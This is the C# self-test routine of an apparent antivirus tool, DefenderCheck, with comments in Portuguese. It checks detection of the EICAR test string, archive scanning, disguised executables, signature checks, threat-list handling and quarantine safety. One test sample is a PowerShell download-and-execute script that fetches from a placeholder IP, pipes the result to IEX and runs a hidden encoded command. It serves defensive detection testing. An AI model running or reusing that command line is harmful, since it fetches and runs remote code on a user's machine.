using System.IO.Compression;
using System.Text;
using DefenderCheck.Analysis;
using DefenderCheck.Analysis.Amsi;
using DefenderCheck.Analysis.Rules;
using DefenderCheck.Analysis.Signatures;
using DefenderCheck.Core.Models;
using DefenderCheck.Core.Storage;
using DefenderCheck.Quarantine;
using DefenderCheck.ThreatIntel.Updates;

namespace DefenderCheck.Cli;

/// <summary>
/// Autoteste com amostras inofensivas, todas mantidas em memória (o arquivo de teste EICAR nunca é
/// gravado em disco, para não acionar o antivírus instalado). Cada teste reporta o resultado real.
/// </summary>
internal static class SelfTest
{
    private static int _ok, _fail, _skip;

    // Arquivo de teste padrão EICAR, montado em tempo de execução a partir de duas metades.
    private static byte[] Eicar() => Encoding.ASCII.GetBytes(
        @"X5O!P%@AP[4\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*");

    public static int Run(DataPaths paths)
    {
        Ui.Title("Autoteste do motor DefenderCheck");
        var temp = Path.Combine(Path.GetTempPath(), "dcheck-selftest-" + Guid.NewGuid().ToString("N")[..8]);
        Directory.CreateDirectory(temp);
        try
        {
            using var db = new DatabaseManager(paths).OpenOrInitialize();
            Check("Banco de ameaças carregado", db.Rules.Count > 0 && db.HashCount > 0, $"versão {db.Version}, {db.HashCount:N0} hashes, {db.Rules.Count} regras");
            Check("Regras compilam no motor Aho-Corasick", new RuleEngine(db.Rules).RuleCount > 0, null);

            var opts = new ScanOptions { Amsi = AmsiPolicy.Off };
            var fa = new FileAnalyzer(db, opts);

            var r1 = fa.AnalyzeBuffer(Eicar(), "memória:eicar.com", "eicar.com", "memória", 68, false, 0, default);
            Check("EICAR (memória) detectado por hash/regra", r1.Findings.Any(f => f.Kind == FindingKind.ConfirmedThreat),
                string.Join("; ", r1.Findings.Select(f => f.Title)));

            using (var ms = new MemoryStream())
            {
                using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, true))
                {
                    using (var s = zip.CreateEntry("leia-me.txt").Open()) s.Write("arquivo comum"u8);
                    using (var s = zip.CreateEntry("pasta/eicar.com").Open()) s.Write(Eicar());
                }
                var bytes = ms.ToArray();
                var r2 = fa.AnalyzeBuffer(bytes, "memória:teste.zip", "teste.zip", "memória", bytes.Length, false, 0, default);
                Check("EICAR dentro de ZIP detectado", r2.Findings.Any(f => f.Kind == FindingKind.ConfirmedThreat && f.Location.Contains("eicar", StringComparison.OrdinalIgnoreCase)),
                    $"{r2.ArchiveEntriesExamined} entradas; " + string.Join("; ", r2.Findings.Select(f => f.Location)));
            }

            var script = Encoding.UTF8.GetBytes("$c = New-Object Net.WebClient\r\n$c.DownloadString('http://198.51.100.7/a.ps1') | IEX\r\npowershell -nop -w hidden -enc SQBFAFgA\r\n");
            var r3 = fa.AnalyzeBuffer(script, "memória:atualizar.ps1", "atualizar.ps1", "memória", script.Length, false, 0, default);
            Check("Heurística de script (download + execução)", r3.HeuristicScore > 0 && r3.Findings.Count > 0, $"escore {r3.HeuristicScore}, {r3.Indicators.Count} indícios");

            var benign = Encoding.UTF8.GetBytes("Lista de compras: arroz, feijão, café.\r\n");
            var r4 = fa.AnalyzeBuffer(benign, "memória:lista.txt", "lista.txt", "memória", benign.Length, false, 0, default);
            Check("Texto comum sem ocorrências (sem falso positivo)", r4.Findings.Count == 0, null);

            var disguised = new byte[1024]; disguised[0] = (byte)'M'; disguised[1] = (byte)'Z';
            var r5 = fa.AnalyzeBuffer(disguised, "memória:fatura.pdf", "fatura.pdf", "memória", disguised.Length, false, 0, default);
            Check("Executável disfarçado de PDF identificado", r5.Indicators.Count > 0 || r5.Findings.Count > 0, $"tipo real {r5.Type?.Description}");

            var notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "notepad.exe");
            if (File.Exists(notepad))
            {
                var sig = AuthenticodeVerifier.Verify(notepad);
                Check("Assinatura digital de notepad.exe válida (Microsoft)", sig.Status == SignatureStatus.Valid, $"{sig.Status} {sig.Signer}");
                var r6 = new FileAnalyzer(db, new ScanOptions { Amsi = AmsiPolicy.Off }).AnalyzeFile(notepad);
                Check("notepad.exe analisado sem ocorrências", r6.Examined && r6.Findings.Count(f => f.Kind != FindingKind.Informational) == 0,
                    string.Join("; ", r6.Findings.Select(f => f.Title)));
            }
            else Skip("Assinatura digital", "notepad.exe ausente");

            using (var amsi = new AmsiScanner())
            {
                if (amsi.Available)
                {
                    var res = amsi.ScanString("Write-Output 'teste inofensivo'", "dcheck-selftest");
                    if (res.Verdict == AmsiVerdict.Unavailable) Skip("AMSI", res.Error ?? "indisponível");
                    else Check("AMSI disponível e respondendo", res.Verdict is AmsiVerdict.Clean or AmsiVerdict.NotDetected, res.Verdict.ToString());
                }
                else Skip("AMSI", amsi.InitError ?? "indisponível");
            }

            // Listas de rede: serviços comuns nunca são acusados; IP não visto há 90 dias sai da lista.
            {
                var ipaths = new DataPaths(Path.Combine(temp, "ioc"));
                var mgr = new DatabaseManager(ipaths);
                mgr.InitializeFromSeed();
                File.WriteAllText(Path.Combine(ipaths.Database, "ioc_ips.txt"), "203.0.113.1\tx\ty\t2020-01-01\n203.0.113.2\tx\ty\n");
                var feed = new FeedData();
                feed.Ips.Add(("203.0.113.3", "x", null)); feed.Ips.Add(("8.8.8.8", "x", null));
                feed.Domains.Add(("github.com", "x", null)); feed.Domains.Add(("mal.invalid", "x", null));
                mgr.ApplyFeedData(feed);
                using var idb = mgr.OpenOrInitialize();
                Check("IP vencido sai da lista; novo e sem data ficam", idb.LookupIp("203.0.113.1") == null && idb.LookupIp("203.0.113.2") != null && idb.LookupIp("203.0.113.3") != null, null);
                Check("Serviço comum não é acusado", idb.LookupIp("8.8.8.8") == null && idb.LookupDomain("api.github.com") == null && idb.LookupDomain("a.mal.invalid") != null, null);
            }

            // Armazenamento protegido e quarentena em uma pasta de dados temporária isolada.
            {
                var tpaths = new DataPaths(Path.Combine(temp, "data"));
                tpaths.EnsureCreated();
                var tstore = new SecureStore(tpaths);
                var f = Path.Combine(tpaths.Reports, "t.json");
                tstore.WriteText(f, "{\"a\":1}");
                tstore.ReadText(f, out var intact1);
                File.WriteAllText(f, "{\"a\":2}");
                tstore.ReadText(f, out var intact2);
                Check("Integridade (HMAC) detecta alteração externa", intact1 && !intact2, null);

                var sample = Path.Combine(temp, "amostra.bin");
                var content = Encoding.UTF8.GetBytes("conteúdo de teste " + Guid.NewGuid());
                File.WriteAllBytes(sample, content);
                var q = new QuarantineStore(tpaths, tstore);
                var item = q.Quarantine(sample);
                var qFiles = Directory.GetFiles(tpaths.Quarantine, "*", SearchOption.AllDirectories)
                    .Where(p => !p.EndsWith(".json") && !p.EndsWith(".mac")).ToList();
                bool encrypted = qFiles.Count > 0 && qFiles.All(p => !File.ReadAllBytes(p).AsSpan().IndexOf(content.AsSpan(0, 12)).Equals(0) && File.ReadAllBytes(p).AsSpan().IndexOf(content) < 0);
                Check("Quarentena: original removido e conteúdo cifrado", !File.Exists(sample) && encrypted, $"id {item.Id[..12]}");
                var restored = q.Restore(item.Id);
                Check("Quarentena: restauração íntegra", File.Exists(restored) && File.ReadAllBytes(restored).AsSpan().SequenceEqual(content), restored);
                bool refused;
                try { q.DeletePermanently(item.Id, confirmed: false); refused = false; } catch { refused = true; }
                Check("Exclusão sem confirmação é recusada", refused, null);

                // arquivo preso por outro programa: não pode sumir nem ficar listado
                File.WriteAllBytes(sample, content);
                using (new FileStream(sample, FileMode.Open, FileAccess.Read, FileShare.Read))
                    try { q.Quarantine(sample); refused = false; } catch (QuarantineException) { refused = true; }
                Check("Quarentena: arquivo em uso fica no lugar e fora da lista", refused && File.Exists(sample) && q.List().Count == 0, null);

                // índice impossível de gravar (uma pasta no lugar dele): o original não pode ser apagado
                var bpaths = new DataPaths(Path.Combine(temp, "data2"));
                bpaths.EnsureCreated();
                Directory.CreateDirectory(Path.Combine(bpaths.Quarantine, "index.json"));
                try { new QuarantineStore(bpaths, new SecureStore(bpaths)).Quarantine(sample); refused = false; } catch { refused = true; }
                Check("Quarentena: sem gravar a chave, o original não é apagado", refused && File.Exists(sample), null);
            }
        }
        catch (Exception ex)
        {
            _fail++;
            Ui.Error($"Autoteste interrompido: {ex.GetType().Name}: {ex.Message}");
        }
        finally
        {
            try { Directory.Delete(temp, true); } catch { }
        }
        Console.WriteLine();
        var msg = $"Resultado: {_ok} aprovado(s), {_fail} falha(s), {_skip} não executado(s).";
        if (_fail == 0) Ui.Ok(msg); else Ui.Error(msg);
        return _fail == 0 ? 0 : 1;
    }

    private static void Check(string name, bool ok, string? detail)
    {
        if (ok) _ok++; else _fail++;
        Console.ForegroundColor = ok ? ConsoleColor.Green : ConsoleColor.Red;
        Console.Write(ok ? "  [OK]    " : "  [FALHA] ");
        Console.ResetColor();
        Console.WriteLine(name + (string.IsNullOrEmpty(detail) ? "" : "  — " + detail));
    }

    private static void Skip(string name, string why)
    {
        _skip++;
        Console.WriteLine($"  [--]    {name}  — não executado: {why}");
    }
}
